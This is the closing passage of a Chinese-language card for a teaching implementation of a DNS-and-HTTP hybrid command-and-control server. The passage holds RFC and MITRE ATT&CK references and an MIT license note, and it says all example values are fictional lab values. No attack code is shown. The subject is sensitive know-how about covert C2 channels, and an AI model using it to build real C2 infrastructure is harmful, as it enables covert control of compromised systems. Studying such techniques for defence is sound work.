| RFC 1035：Domain Names - Implementation and Specification | <https://www.rfc-editor.org/rfc/rfc1035> | 单标签 63 字节上限、UDP 512 字节上限与 `TC` 截断、TCP 2 字节长度前缀 |
| RFC 4648：The Base16, Base32, and Base64 Data Encodings | <https://www.rfc-editor.org/rfc/rfc4648> | base32 与 base64 标准编码及无填充形式 |
| RFC 6761：Special-Use Domain Names | <https://www.rfc-editor.org/rfc/rfc6761> | `.test` 保留测试域，仅用于离线教学 |
| RFC 8259 / RFC 9110 / RFC 6585 | <https://www.rfc-editor.org/rfc/rfc8259> ；<https://www.rfc-editor.org/rfc/rfc9110> ；<https://www.rfc-editor.org/rfc/rfc6585> | JSON 语法与 UTF-8；HTTP `400`/`401`/`404`/`409`/`413`/`503` 与 `429` |
| MITRE ATT&CK：T1071.004 DNS；T1071.001 Web Protocols | <https://attack.mitre.org/techniques/T1071/004/> ；<https://attack.mitre.org/techniques/T1071/001/> | Application Layer Protocol 的 DNS 与 Web Protocols 子技术，Command and Control 战术 |

### 许可

本卡文字与 `自研DNS与HTTP混合C2服务端.go` 教学实现为项目原创内容，采用 MIT 许可，编写日期 2026-12-23。文中引用的 Go 标准库与 `golang.org/x/net` 名称、RFC 编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；`golang.org/x/net` 遵循 BSD-3-Clause 许可，第三方组件的使用与分发遵守其原许可。示例中的 `127.0.0.1`、`5353`、`8443`、`lab.test`、`a1b2c3d4e5f60718`、`0f1e2d3c4b5a6978` 与 JSONL 时间戳均为隔离靶场或虚构值，不含真实 C2 地址、令牌、凭据与密钥。

取得日期：2026-12-23。
